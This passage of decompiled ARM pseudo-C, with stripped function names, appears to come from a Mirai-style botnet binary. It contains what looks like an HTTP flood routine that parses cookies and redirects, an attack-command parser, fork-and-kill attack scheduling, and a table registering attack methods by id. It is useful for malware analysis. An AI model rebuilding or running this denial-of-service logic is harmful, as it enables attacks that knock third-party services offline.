            iVar9 = FUN_00027bb4(local_517c);
            FUN_00027cc8(local_517c + iVar9,DAT_00009b5c);
            uVar11 = FUN_00027bb4(iVar3);
            iVar9 = FUN_00027bb4(local_517c);
            FUN_00027d20(uVar11,10,local_517c + iVar9);
            iVar9 = FUN_00027bb4(local_517c);
            FUN_00027cc8(local_517c + iVar9,DAT_00009b74);
          }
          if (0 < piVar14[4]) {
            iVar9 = FUN_00027bb4(local_517c);
            FUN_00027cc8(local_517c + iVar9,DAT_00009b68);
            local_2c = 0;
            if (0 < piVar14[4]) {
              do {
                iVar9 = FUN_00027bb4(local_517c);
                FUN_00027cc8(local_517c + iVar9,piVar14 + local_2c * 0x20 + 5);
                iVar9 = FUN_00027bb4(local_517c);
                FUN_00027cc8(local_517c + iVar9,DAT_00009b6c);
                local_2c = local_2c + 1;
              } while (local_2c < piVar14[4]);
            }
            iVar9 = FUN_00027bb4(local_517c);
            FUN_00027cc8(local_517c + iVar9,DAT_00009b74);
          }
          iVar9 = FUN_00027bb4(local_517c);
          FUN_00027cc8(local_517c + iVar9,DAT_00009b74);
          if (iVar3 != 0) {
            iVar9 = FUN_00027bb4(local_517c);
            FUN_00027cc8(local_517c + iVar9,iVar3);
          }
          iVar9 = FUN_00027c48(iVar20,piVar14 + -3);
          if (iVar9 == 0) {
            FUN_00027cc8(iVar20,piVar14 + -3);
          }
          iVar9 = piVar14[-0x16b];
          uVar11 = FUN_00027bb4(local_517c);
          FUN_0002f42c(iVar9,local_517c,uVar11,0x4000);
          uVar12 = piVar14[-0x16b];
          local_cc[uVar12 >> 5] = local_cc[uVar12 >> 5] | 1 << (uVar12 & 0x1f);
          *(undefined1 *)(piVar14 + -0x16a) = 6;
          if (iVar6 < (int)uVar12) {
            iVar6 = uVar12 + 1;
          }
          piVar14[-0x168] = iVar5;
          goto LAB_00009160;
        }
        *(char *)(piVar14 + -0x16a) = (char)iVar9;
LAB_00009194:
        local_4c = 0;
        local_48 = 0;
        local_44 = 0;
        local_40 = 0;
        if (piVar14[-0x16b] != -1) {
          FUN_00032800();
        }
        iVar9 = FUN_0002f5b8(2,1,0);
        piVar14[-0x16b] = iVar9;
        if (iVar9 != -1) {
          uVar12 = FUN_000283a0(iVar9,3,0);
          FUN_000283a0(iVar9,4,uVar12 | 0x800);
          local_2c = 0xffff;
          FUN_0002f570(piVar14[-0x16b],0,8,&local_2c,4);
          local_48 = piVar14[-0x167];
          *(undefined1 *)(piVar14 + -0x16a) = 2;
          local_4c = CONCAT22((ushort)(uVar8 >> 8) & 0xff | (ushort)(local_518c << 8),2);
          piVar14[-0x169] = iVar5;
          FUN_0002f0e0(piVar14[-0x16b],&local_4c,0x10);
          uVar12 = piVar14[-0x16b];
          puVar16 = auStack_28 + (uVar12 >> 5) * 4;
LAB_00009284:
          *(uint *)(puVar16 + -0x124) = *(uint *)(puVar16 + -0x124) | 1 << (uVar12 & 0x1f);
          if (iVar6 < (int)uVar12) {
            iVar6 = uVar12 + 1;
            goto LAB_000092a4;
          }
        }
LAB_00009160:
        iVar4 = iVar4 + 1;
        piVar14 = piVar14 + 0x311;
      } while (iVar4 != iVar7);
LAB_000092bc:
    } while (iVar6 == 0);
    local_3c = 1;
    local_38 = 0;
    iVar4 = FUN_00028988(iVar6,local_cc,local_14c,0,&local_3c);
    iVar5 = FUN_00028b7c(0);
  } while (iVar4 < 1);
  local_5154 = 0;
LAB_00009378:
  uVar12 = local_5188[-0x16b];
  if (uVar12 != 0xffffffff) {
    iVar4 = (uVar12 >> 5) * 4;
    uVar17 = uVar12 & 0x1f;
    if ((local_14c[uVar12 >> 5] >> uVar17 & 1U) != 0) {
      local_30 = 0;
      local_34 = 4;
      iVar4 = FUN_0002f1dc(uVar12,1,4,&local_30,&local_34);
      if (iVar4 != 0 || local_30 != 0) {
        FUN_00032800(local_5188[-0x16b]);
        local_5188[-0x16b] = -1;
        *(undefined1 *)(local_5188 + -0x16a) = 0;
        goto LAB_00009358;
      }
      uVar17 = local_5188[-0x16b] & 0x1f;
      iVar4 = ((uint)local_5188[-0x16b] >> 5) << 2;
      *(undefined1 *)(local_5188 + -0x16a) = 4;
    }
    if ((*(int *)((int)local_cc + iVar4) >> uVar17 & 1U) == 0) goto LAB_00009358;
    cVar1 = (char)local_5188[-0x16a];
    if (cVar1 == '\x06') {
      FUN_00027cfc(pbVar15,0x2800);
      iVar4 = FUN_0002f2a8(local_5188[-0x16b],pbVar15,0x2800,0x4002);
      if (iVar4 < 1) {
LAB_0000a0bc:
        FUN_00032800(local_5188[-0x16b]);
        local_5188[-0x16b] = -1;
        *(undefined1 *)(local_5188 + -0x16a) = 0;
      }
      else {
        iVar6 = FUN_00027de4(pbVar15,iVar4,DAT_00009b80,4);
        if ((iVar6 != -1) || (0x27ff < iVar4)) {
          iVar6 = FUN_00027de4(pbVar15,iVar4,DAT_00009b80,4);
          pbVar15[iVar6] = 0;
          uVar11 = FUN_00021658(0x2e,0);
          iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
          if (iVar6 != -1) {
            *local_5188 = 2;
          }
          uVar11 = FUN_00021658(0x2d,0);
          iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
          if (iVar6 != -1) {
            *local_5188 = 1;
          }
          local_5188[1] = 0;
          uVar11 = FUN_00021658(0x2c,0);
          iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
          if (iVar6 != -1) {
            uVar11 = FUN_00021658(0x2c,0);
            iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
            if (pbVar15[iVar6] == 0x20) {
              iVar6 = iVar6 + 1;
            }
            pbVar21 = pbVar15 + iVar6;
            iVar9 = FUN_00027de4(pbVar21,iVar4 - iVar6,DAT_00009b74,2);
            if (iVar9 != -1) {
              if (1 < iVar9) {
                iVar9 = iVar9 + -2;
              }
              abStack_514e[iVar6 + iVar9 + 1] = 0;
              uVar11 = FUN_00027bb4(pbVar21);
              uVar13 = FUN_00021658(0x2b,0);
              iVar6 = FUN_00027e50(pbVar21,uVar11,uVar13);
              if (iVar6 != 0) {
                local_5188[1] = 1;
              }
            }
          }
          local_5188[2] = 0;
          uVar11 = FUN_00021658(0x29,0);
          iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
          if (iVar6 != -1) {
            uVar11 = FUN_00021658(0x29,0);
            iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
            if (pbVar15[iVar6] == 0x20) {
              iVar6 = iVar6 + 1;
            }
            pbVar21 = pbVar15 + iVar6;
            iVar9 = FUN_00027de4(pbVar21,iVar4 - iVar6,DAT_00009b74,2);
            if (iVar9 != -1) {
              if (1 < iVar9) {
                iVar9 = iVar9 + -2;
              }
              abStack_514e[iVar6 + iVar9 + 1] = 0;
              uVar11 = FUN_00027bb4(pbVar21);
              uVar13 = FUN_00021658(0x2a,0);
              iVar6 = FUN_00027e50(pbVar21,uVar11,uVar13);
              if (iVar6 != 0) {
                local_5188[2] = 1;
              }
            }
          }
          uVar11 = FUN_00021658(0x28,0);
          iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
          if (iVar6 == -1) {
            local_5188[3] = 0;
          }
          else {
            uVar11 = FUN_00021658(0x28,0);
            iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
            if (pbVar15[iVar6] == 0x20) {
              iVar6 = iVar6 + 1;
            }
            iVar9 = FUN_00027de4(pbVar15 + iVar6,iVar4 - iVar6,DAT_00009b74,2);
            if (iVar9 != -1) {
              if (1 < iVar9) {
                iVar9 = iVar9 + -2;
              }
              abStack_514e[iVar6 + iVar9 + 1] = 0;
              iVar6 = FUN_00027ecc(pbVar15 + iVar6,10);
              local_5188[3] = iVar6;
            }
          }
          iVar6 = 0;
LAB_00009ebc:
          do {
            pbVar21 = pbVar15 + iVar6;
            uVar11 = FUN_00021658(0x27,0);
            iVar9 = FUN_00027e50(pbVar21,iVar4,uVar11);
            if ((iVar9 == -1) || (4 < local_5188[4])) goto LAB_0000a0f4;
            uVar11 = FUN_00021658(0x27,0);
            iVar20 = FUN_00027e50(pbVar21,iVar4,uVar11);
            iVar9 = iVar20 + iVar6;
            if (pbVar15[iVar9] == 0x20) {
              iVar20 = iVar20 + 1;
            }
            iVar23 = (iVar4 - iVar6) - iVar20;
            pbVar21 = pbVar21 + iVar20;
            if (pbVar15[iVar9] == 0x20) {
              iVar9 = iVar20 + iVar6;
            }
            iVar6 = iVar9;
            iVar9 = FUN_00027de4(pbVar21,iVar23,DAT_00009b74,2);
            if (iVar9 != -1) {
              if (1 < iVar9) {
                iVar9 = iVar9 + -2;
              }
              pbVar19 = pbVar15 + iVar6;
              iVar20 = FUN_00027de4(pbVar21,iVar23,DAT_00009b70,1);
              if (0 < iVar20) {
                iVar9 = FUN_00027de4(pbVar21,iVar23,DAT_00009b70,1);
                iVar9 = iVar9 + -1;
              }
              abStack_514e[iVar6 + iVar9 + 1] = 0;
              local_2c = 0;
              do {
                iVar20 = FUN_00027bb4(pbVar19);
                iVar9 = local_2c;
                if (iVar20 <= local_2c) {
                  if (pbVar19[local_2c] != 0x3d) goto LAB_00009ebc;
                  break;
                }
                pbVar21 = pbVar19 + local_2c;
                local_2c = local_2c + 1;
              } while (*pbVar21 != 0x3d);
              local_2c = 0;
              if (0 < local_5188[4]) {
                do {
                  iVar20 = FUN_00027bdc(pbVar19,local_5188 + local_2c * 0x20 + 5,iVar9);
                  if (iVar20 != 0) goto LAB_00009ebc;
                  local_2c = local_2c + 1;
                } while (local_2c < local_5188[4]);
              }
              iVar9 = FUN_00027bb4(pbVar19);
              if (iVar9 < 0x80) {
                FUN_00027cc8(local_5188 + local_5188[4] * 0x20 + 5,pbVar19);
                local_5188[4] = local_5188[4] + 1;
              }
            }
          } while( true );
        }
      }
      goto LAB_00009358;
    }
    if (cVar1 == '\a') {
      piVar14 = (int *)FUN_0002933c();
      iVar4 = local_5188[0xa5];
      piVar22 = local_5188 + 0xa6;
      while( true ) {
        if (iVar4 == 0x400) {
          thunk_FUN_00036770(piVar22,local_5188 + 0xb6,0x3c0);
          local_5188[0xa5] = local_5188[0xa5] + -0x40;
        }
        *piVar14 = 0;
        iVar4 = FUN_0002f2a8(local_5188[-0x16b],(int)piVar22 + local_5188[0xa5],
                             0x400 - local_5188[0xa5],0x4000);
        if (iVar4 == 0) break;
        if (iVar4 == -1) {
          if (*piVar14 != 0xb) {
            FUN_00032800(local_5188[-0x16b]);
            local_5188[-0x16b] = -1;
            *(undefined1 *)(local_5188 + -0x16a) = 0;
          }
          goto LAB_00009358;
        }
        iVar4 = local_5188[0xa5] + iVar4;
        local_5188[0xa5] = iVar4;
        local_5188[-0x169] = iVar5;
        do {
          iVar6 = local_5188[3];
          if (iVar6 < 1) {
            iVar9 = 0;
          }
          else {
            iVar9 = iVar6;
            if (iVar4 <= iVar6) {
              iVar9 = iVar4;
            }
            iVar6 = iVar6 - iVar9;
            local_5188[3] = iVar6;
            if (*local_5188 == 1) {
              uVar11 = FUN_00021658(0x24,0);
              iVar4 = FUN_00027de4(piVar22,iVar4,uVar11,0xb);
              if (iVar4 != -1) {
                iVar4 = local_5188[0xa5];
                uVar11 = FUN_00021658(0x24,0);
                iVar4 = FUN_00027de4(piVar22,iVar4,uVar11,0xb);
                iVar20 = (int)piVar22 + iVar4;
                iVar6 = FUN_00027de4(iVar20,local_5188[0xa5] - iVar4,DAT_00009b90,1);
                iVar9 = local_5188[4];
                iVar6 = iVar6 + iVar4;
                *(undefined1 *)((int)local_5188 + iVar6 + 0x297) = 0;
                if ((iVar9 < 5) && (iVar4 = FUN_00027bb4(iVar20), iVar4 < 0x80)) {
                  FUN_00027cc8(local_5188 + local_5188[4] * 0x20 + 5,iVar20);
                  iVar9 = local_5188[4];
                  iVar4 = FUN_00027bb4(local_5188 + iVar9 * 0x20 + 5);
                  FUN_00027cc8((int)(local_5188 + iVar9 * 0x20 + 5) + iVar4,DAT_00009b8c);
                  iVar20 = (int)piVar22 + iVar6 + 3;
                  iVar4 = FUN_00027de4(iVar20,local_5188[0xa5] - (iVar6 + 3),DAT_00009b90,1);
                  iVar9 = local_5188[4];
                  *(undefined1 *)((int)local_5188 + iVar4 + iVar6 + 0x29a) = 0;
                  iVar4 = FUN_00027bb4(local_5188 + iVar9 * 0x20 + 5);
                  FUN_00027cc8((int)(local_5188 + iVar9 * 0x20 + 5) + iVar4,iVar20);
                  local_5188[4] = local_5188[4] + 1;
                }
                local_5188[3] = -1;
                *(undefined1 *)(local_5188 + -0x16a) = 10;
                goto LAB_00009358;
              }
              iVar6 = local_5188[3];
            }
          }
          if (iVar6 == 0) {
            if (local_5188[2] == 1) {
              iVar4 = FUN_00027de4(piVar22,local_5188[0xa5],DAT_00009b74,2);
              if (iVar4 != -1) {
                iVar9 = FUN_00027de4(piVar22,local_5188[0xa5],DAT_00009b74,2);
                uVar11 = DAT_00009b70;
                *(undefined1 *)((int)local_5188 + iVar9 + 0x296) = 0;
                iVar4 = FUN_00027de4(piVar22,iVar9,uVar11,1);
                if (iVar4 != -1) {
                  iVar4 = FUN_00027de4(piVar22,iVar9,DAT_00009b70,1);
                  *(undefined1 *)((int)local_5188 + iVar4 + 0x298) = 0;
                }
                iVar4 = FUN_00027ecc(piVar22,0x10);
                if (iVar4 == 0) {
                  *(undefined1 *)(local_5188 + -0x16a) = 1;
                  goto LAB_00009358;
                }
                local_5188[3] = iVar4 + 2;
              }
            }
            else {
              local_5188[3] = local_5188[0xa5] - iVar9;
              if (local_5188[0xa5] - iVar9 == 0) {
                *(undefined1 *)(local_5188 + -0x16a) = 1;
                goto LAB_00009358;
              }
            }
          }
          if (iVar9 == 0) break;
          iVar4 = local_5188[0xa5];
          local_5188[0xa5] = iVar4 - iVar9;
          thunk_FUN_00036770(piVar22,(int)piVar22 + iVar9,iVar4 - iVar9);
          iVar4 = local_5188[0xa5];
          *(undefined1 *)((int)local_5188 + iVar4 + 0x298) = 0;
        } while (iVar4 != 0);
        if ((char)local_5188[-0x16a] != '\a') goto LAB_00009358;
        iVar4 = local_5188[0xa5];
      }
      *piVar14 = 0x68;
      FUN_00032800(local_5188[-0x16b]);
      local_5188[-0x16b] = -1;
      *(undefined1 *)(local_5188 + -0x16a) = 0;
      goto LAB_00009358;
    }
    if (cVar1 != '\n') goto LAB_00009358;
    piVar14 = (int *)FUN_0002933c();
    do {
      *piVar14 = 0;
      iVar4 = FUN_0002f2a8(local_5188[-0x16b],pbVar15,0x2800,0x4000);
      if (iVar4 == 0) {
        *piVar14 = 0x68;
        goto LAB_0000a0bc;
      }
    } while (iVar4 != -1);
    if (*piVar14 != 0xb) goto LAB_0000a0bc;
    if ((char)local_5188[-0x16a] == '\0') goto LAB_00009358;
    goto LAB_0000a1c0;
  }
  goto LAB_00009358;
LAB_0000a0f4:
  uVar11 = FUN_00021658(0x26,0);
  iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
  if (iVar6 != -1) {
    uVar11 = FUN_00021658(0x26,0);
    iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
    if (pbVar15[iVar6] == 0x20) {
      iVar6 = iVar6 + 1;
    }
    pbVar21 = pbVar15 + iVar6;
    iVar9 = FUN_00027de4(pbVar21,iVar4 - iVar6,DAT_00009b74,2);
    if (iVar9 != -1) {
      if (1 < iVar9) {
        iVar9 = iVar9 + -2;
      }
      abStack_514e[iVar6 + iVar9 + 1] = 0;
      iVar4 = FUN_00027de4(pbVar21,iVar9 + 1,DAT_00009b7c,4);
      if (iVar4 == 4) {
        local_2c = 7;
        if (abStack_514e[iVar6 + 5] == 0x73) {
          local_2c = 8;
        }
        thunk_FUN_00036770(pbVar21,pbVar21 + local_2c,(iVar9 + 1) - local_2c);
        local_2c = 0;
        bVar2 = pbVar15[iVar6];
        pbVar19 = pbVar21;
        while (bVar2 != 0) {
          if (bVar2 == 0x2f) {
            *pbVar19 = 0;
            break;
          }
          local_2c = local_2c + 1;
          pbVar19 = pbVar21 + local_2c;
          bVar2 = pbVar21[local_2c];
        }
        iVar4 = FUN_00027bb4(pbVar21);
        if ((0 < iVar4) && (iVar4 = FUN_00027bb4(pbVar21), iVar4 < 0x80)) {
          FUN_00027cc8((int)local_5188 + -0x297,pbVar21);
        }
        iVar4 = FUN_00027bb4(abStack_514e + local_2c + iVar6 + 2);
        if (iVar4 < 0x100) {
          FUN_00027cfc((int)local_5188 + -0x397,0xff);
          iVar4 = FUN_00027bb4(abStack_514e + local_2c + iVar6 + 2);
          if (0 < iVar4) {
            FUN_00027cc8((int)local_5188 + -0x397,abStack_514e + local_2c + iVar6 + 2);
          }
        }
      }
      else if (pbVar15[iVar6] == 0x2f) {
        FUN_00027cfc((int)local_5188 + -0x397,0xff);
        iVar4 = FUN_00027bb4(abStack_514e + local_2c + iVar6 + 2);
        if ((0 < iVar4) &&
           (iVar4 = FUN_00027bb4(abStack_514e + local_2c + iVar6 + 2), iVar4 < 0x100)) {
          FUN_00027cc8((int)local_5188 + -0x397,abStack_514e + local_2c + iVar6 + 2);
        }
      }
LAB_0000a1c0:
      *(undefined1 *)(local_5188 + -0x16a) = 1;
      goto LAB_00009358;
    }
  }
  uVar11 = FUN_00021658(0x25,0);
  iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
  if (iVar6 != -1) {
    uVar11 = FUN_00021658(0x25,0);
    iVar6 = FUN_00027e50(pbVar15,iVar4,uVar11);
    if (pbVar15[iVar6] == 0x20) {
      iVar6 = iVar6 + 1;
    }
    pbVar21 = pbVar15 + iVar6;
    iVar9 = FUN_00027de4(pbVar21,iVar4 - iVar6,DAT_00009b74,2);
    if (iVar9 != -1) {
      if (1 < iVar9) {
        iVar9 = iVar9 + -2;
      }
      abStack_514e[iVar6 + iVar9 + 1] = 0;
      local_2c = 0;
      uVar12 = (uint)pbVar15[iVar6];
      pbVar19 = pbVar21;
      if (uVar12 - 0x30 < 10) {
        iVar6 = 1;
        do {
          local_2c = iVar6;
          uVar12 = (uint)pbVar21[local_2c];
          pbVar19 = pbVar21 + local_2c;
          iVar6 = local_2c + 1;
        } while (uVar12 - 0x30 < 10);
      }
      if (uVar12 != 0) {
        *pbVar19 = 0;
        iVar6 = local_2c + 1;
        iVar4 = iVar6;
        if (pbVar21[iVar6] == 0x20) {
          iVar4 = local_2c + 2;
        }
        local_2c = iVar6;
        if (pbVar21[iVar6] == 0x20) {
          local_2c = iVar4;
        }
        uVar11 = FUN_00027bb4(pbVar21 + iVar4);
        iVar4 = FUN_00027e50(pbVar21 + iVar4,uVar11,DAT_00009b78);
        if (iVar4 != -1) {
          pbVar19 = pbVar21 + local_2c;
          uVar11 = FUN_00027bb4(pbVar19);
          iVar4 = FUN_00027e50(pbVar19,uVar11,DAT_00009b78);
          local_2c = local_2c + iVar4;
        }
        if (pbVar21[local_2c] == 0x22) {
          local_2c = local_2c + 1;
          pbVar19 = pbVar21 + local_2c;
          iVar4 = FUN_00027bb4(pbVar19);
          if (pbVar19[iVar4 + -1] == 0x22) {
            pbVar19 = pbVar21 + local_2c;
            iVar4 = FUN_00027bb4(pbVar19);
            pbVar19[iVar4 + -1] = 0;
          }
        }
        iVar4 = FUN_00027ecc(pbVar21,10);
        if (iVar4 - 1U < 9) {
          while (uVar12 = FUN_00028b7c(0), uVar12 < (uint)(iVar4 + iVar5)) {
            FUN_000326a8(1);
          }
        }
        iVar4 = local_2c;
        pbVar19 = pbVar21 + local_2c;
        uVar11 = FUN_00027bb4(pbVar19);
        iVar6 = FUN_00027e50(pbVar19,uVar11,DAT_00009b7c);
        if (iVar6 == 4) {
          local_2c = 7;
          if (pbVar19[4] == 0x73) {
            local_2c = 8;
          }
          thunk_FUN_00036770(pbVar19,pbVar19 + local_2c,(1 - local_2c) + iVar9);
          local_2c = 0;
          bVar2 = pbVar21[iVar4];
          pbVar21 = pbVar19;
          while (bVar2 != 0) {
            if (bVar2 == 0x2f) {
              *pbVar21 = 0;
              break;
            }
            local_2c = local_2c + 1;
            pbVar21 = pbVar19 + local_2c;
            bVar2 = pbVar19[local_2c];
          }
          iVar4 = FUN_00027bb4(pbVar19);
          if ((0 < iVar4) && (iVar4 = FUN_00027bb4(pbVar19), iVar4 < 0x80)) {
            FUN_00027cc8((int)local_5188 + -0x297,pbVar19);
          }
          iVar4 = FUN_00027bb4(pbVar19 + local_2c + 1);
          if (iVar4 < 0x100) {
            FUN_00027cfc((int)local_5188 + -0x397,0xff);
            iVar4 = FUN_00027bb4(pbVar19 + local_2c + 1);
            if (0 < iVar4) {
              FUN_00027cc8((int)local_5188 + -0x397,pbVar19 + local_2c + 1);
            }
          }
        }
        else if ((pbVar21[iVar4] == 0x2f) &&
                (iVar4 = FUN_00027bb4(pbVar19 + local_2c + 1), iVar4 < 0x100)) {
          FUN_00027cfc((int)local_5188 + -0x397,0xff);
          iVar4 = FUN_00027bb4(pbVar19 + local_2c + 1);
          if (0 < iVar4) {
            FUN_00027cc8((int)local_5188 + -0x397,pbVar19 + local_2c + 1);
          }
        }
        thunk_FUN_00036770((int)local_5188 + -0x15,DAT_00009b88,4);
        *(undefined1 *)(local_5188 + -0x16a) = 10;
        goto LAB_00009358;
      }
    }
  }
  iVar6 = FUN_00027de4(pbVar15,iVar4,DAT_00009b80,4);
  iVar9 = FUN_00027c48((int)local_5188 + -0x15,DAT_00009b84);
  if ((iVar9 == 0) && (iVar9 = FUN_00027c48((int)local_5188 + -0x15,DAT_00009b88), iVar9 == 0)) {
    if (iVar6 < iVar4) {
      *(undefined1 *)(local_5188 + -0x16a) = 10;
    }
    else {
      *(undefined1 *)(local_5188 + -0x16a) = 1;
    }
  }
  else {
    *(undefined1 *)(local_5188 + -0x16a) = 7;
  }
  FUN_0002f2a8(local_5188[-0x16b],pbVar15,iVar6,0x4000);
LAB_00009358:
  local_5154 = local_5154 + 1;
  local_5188 = local_5188 + 0x311;
  if (local_5154 == iVar7) goto LAB_00009098;
  goto LAB_00009378;
}

// ---------------------------------------------------------
// Function: FUN_0000aacc @ 0000aacc
// ---------------------------------------------------------

undefined4 FUN_0000aacc(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar2 = 0;
      puVar1 = param_2 + 2;
      do {
        param_2 = puVar1;
        iVar2 = iVar2 + 1;
        if (param_1 == iVar2) {
          return param_4;
        }
        puVar1 = param_2 + 2;
      } while (*(byte *)(param_2 + 1) != param_3);
    }
    param_4 = *param_2;
  }
  return param_4;
}

// ---------------------------------------------------------
// Function: FUN_0000ab28 @ 0000ab28
// ---------------------------------------------------------

undefined4 FUN_0000ab28(void)

{
  int iVar1;
  undefined4 in_r3;
  
  iVar1 = FUN_0000aacc();
  if (iVar1 != 0) {
    in_r3 = FUN_0002e92c();
  }
  return in_r3;
}

// ---------------------------------------------------------
// Function: FUN_0000ab54 @ 0000ab54
// ---------------------------------------------------------

undefined4 FUN_0000ab54(void)

{
  int iVar1;
  undefined4 in_r3;
  
  iVar1 = FUN_0000aacc();
  if (iVar1 != 0) {
    in_r3 = FUN_00027ecc(iVar1,10);
  }
  return in_r3;
}

// ---------------------------------------------------------
// Function: FUN_0000ab84 @ 0000ab84
// ---------------------------------------------------------

void FUN_0000ab84(undefined4 param_1,uint param_2,undefined4 param_3,undefined4 param_4,
                 undefined1 param_5,undefined4 param_6)

{
  int iVar1;
  uint uVar2;
  undefined4 *puVar3;
  
  iVar1 = FUN_0003210c();
  if (0 < iVar1 || iVar1 == -1) {
    return;
  }
  iVar1 = FUN_0003210c();
  if (iVar1 == -1) {
                    /* WARNING: Subroutine does not return */
    FUN_000317dc(0);
  }
  if (iVar1 == 0) {
    iVar1 = FUN_000285b8();
    FUN_000326a8(param_1);
    if (1 < iVar1) {
      FUN_0002871c(iVar1,9);
    }
                    /* WARNING: Subroutine does not return */
    FUN_000317dc(0);
  }
  if (*DAT_0000ac84 != 0) {
    puVar3 = *(undefined4 **)*DAT_0000ac88;
    if (*(byte *)(puVar3 + 1) != param_2) {
      uVar2 = 0;
      do {
        uVar2 = uVar2 + 1;
        if (uVar2 == *DAT_0000ac84) goto LAB_0000ac54;
        puVar3 = (undefined4 *)((int *)*DAT_0000ac88)[uVar2];
      } while (*(byte *)(puVar3 + 1) != param_2);
    }
    (*(code *)*puVar3)(param_3,param_4,param_5,param_6);
  }
LAB_0000ac54:
                    /* WARNING: Subroutine does not return */
  FUN_000317dc(0);
}

// ---------------------------------------------------------
// Function: FUN_0000ac8c @ 0000ac8c
// ---------------------------------------------------------

void FUN_0000ac8c(void)

{
  int iVar1;
  int iVar2;
  
  iVar1 = DAT_0000acf0;
  iVar2 = 0;
  do {
    while (*(int *)(iVar2 + iVar1) != 0) {
      FUN_0002871c(*(int *)(iVar2 + iVar1),9);
      *(undefined4 *)(iVar2 + DAT_0000acf0) = 0;
      iVar2 = iVar2 + 4;
      if (iVar2 == 0x20) {
        return;
      }
    }
    *(undefined4 *)(iVar2 + DAT_0000acf0) = 0;
    iVar2 = iVar2 + 4;
  } while (iVar2 != 0x20);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000acf4 @ 0000acf4
// ---------------------------------------------------------

void FUN_0000acf4(uint *param_1,uint param_2)

{
  int iVar1;
  uint uVar2;
  undefined2 *puVar3;
  byte *pbVar4;
  undefined4 *puVar5;
  uint uVar6;
  undefined4 uVar7;
  int iVar8;
  undefined4 *puVar9;
  uint uVar10;
  uint *puVar11;
  int iVar12;
  byte *pbVar13;
  uint uVar14;
  undefined2 *puVar15;
  uint *local_30;
  
  if (3 < param_2) {
    uVar6 = *param_1;
    if ((((param_2 != 4) && (uVar2 = param_1[1], param_2 != 5)) &&
        (uVar14 = (uint)*(byte *)((int)param_1 + 5), uVar14 != 0)) &&
       (puVar9 = (undefined4 *)(param_2 - 6), (undefined4 *)(uVar14 * 5) <= puVar9)) {
      puVar3 = (undefined2 *)FUN_00030140(uVar14,0x18);
      iVar12 = param_2 + uVar14 * -5;
      pbVar13 = (byte *)((int)param_1 + 0xb);
      puVar15 = puVar3;
      do {
        pbVar4 = pbVar13;
        uVar7 = *(undefined4 *)(pbVar4 + -5);
        *(undefined4 *)(puVar15 + 8) = uVar7;
        puVar9 = (undefined4 *)((int)puVar9 + -5);
        *(byte *)(puVar15 + 10) = pbVar4[-1];
        *(undefined4 *)(puVar15 + 2) = uVar7;
        *puVar15 = 2;
        puVar15 = puVar15 + 0xc;
        pbVar13 = pbVar4 + 5;
      } while (puVar9 != (undefined4 *)(iVar12 + -6));
      if (puVar9 != (undefined4 *)0x0) {
        param_1 = (uint *)(uint)*pbVar4;
        if (param_1 == (uint *)0x0) {
          puVar9 = (undefined4 *)0x0;
LAB_0000aea4:
          puVar5 = (undefined4 *)FUN_0002933c();
          *puVar5 = 0;
          FUN_0000ab84(uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 |
                       uVar6 << 0x18,(char)uVar2,uVar14,puVar3,param_1,puVar9);
        }
        else {
          puVar9 = (undefined4 *)FUN_00030140(param_1,8);
          if ((iVar12 != 7) && (*(byte *)(puVar9 + 1) = pbVar4[1], iVar12 != 8)) {
            uVar10 = (uint)pbVar4[2];
            iVar12 = iVar12 + -9;
            if ((int)uVar10 <= iVar12) {
              local_30 = (uint *)0x0;
              pbVar13 = pbVar4 + 3;
              puVar5 = puVar9;
              while( true ) {
                uVar7 = FUN_00030140(uVar10 + 1,1);
                *puVar5 = uVar7;
                local_30 = (uint *)((int)local_30 + 1);
                FUN_00027ca4(uVar7,pbVar13,uVar10);
                puVar5 = puVar9 + (int)local_30 * 2;
                if (local_30 == param_1) goto LAB_0000aea4;
                iVar8 = iVar12 - uVar10;
                if (iVar8 == 0) break;
                *(byte *)(puVar5 + 1) = pbVar13[uVar10];
                iVar12 = iVar8 + -2;
                iVar1 = uVar10 + 2;
                if ((iVar8 == 1) ||
                   (uVar10 = (uint)pbVar13[uVar10 + 1], pbVar13 = pbVar13 + iVar1,
                   iVar12 < (int)uVar10)) break;
              }
            }
          }
        }
      }
      if (puVar3 != (undefined2 *)0x0) {
        FUN_000308a4(puVar3);
      }
      if (puVar9 != (undefined4 *)0x0) {
        if (param_1 != (uint *)0x0) {
          puVar11 = (uint *)0x0;
          do {
            iVar12 = (int)puVar11 * 2;
            puVar11 = (uint *)((int)puVar11 + 1);
            if (puVar9[iVar12] != 0) {
              FUN_000308a4();
            }
          } while (param_1 != puVar11);
        }
        FUN_000308a4(puVar9);
      }
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000af10 @ 0000af10
// ---------------------------------------------------------

void FUN_0000af10(undefined1 param_1,undefined4 param_2)

{
  byte bVar1;
  byte *pbVar2;
  int *piVar3;
  undefined4 *puVar4;
  int iVar5;
  
  puVar4 = (undefined4 *)FUN_00030140(1,8);
  piVar3 = DAT_0000af70;
  pbVar2 = DAT_0000af6c;
  bVar1 = *DAT_0000af6c;
  iVar5 = *DAT_0000af70;
  *(undefined1 *)(puVar4 + 1) = param_1;
  *puVar4 = param_2;
  iVar5 = FUN_00030280(iVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)(iVar5 + (uint)bVar1 * 4) = puVar4;
  *piVar3 = iVar5;
  *pbVar2 = bVar1 + 1;
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000af74 @ 0000af74
// ---------------------------------------------------------

undefined4 FUN_0000af74(void)

{
  FUN_0000af10(0,DAT_0000b01c);
  FUN_0000af10(1,DAT_0000b020);
  FUN_0000af10(2,DAT_0000b024);
  FUN_0000af10(9,DAT_0000b028);
  FUN_0000af10(3,DAT_0000b02c);
  FUN_0000af10(4,DAT_0000b030);
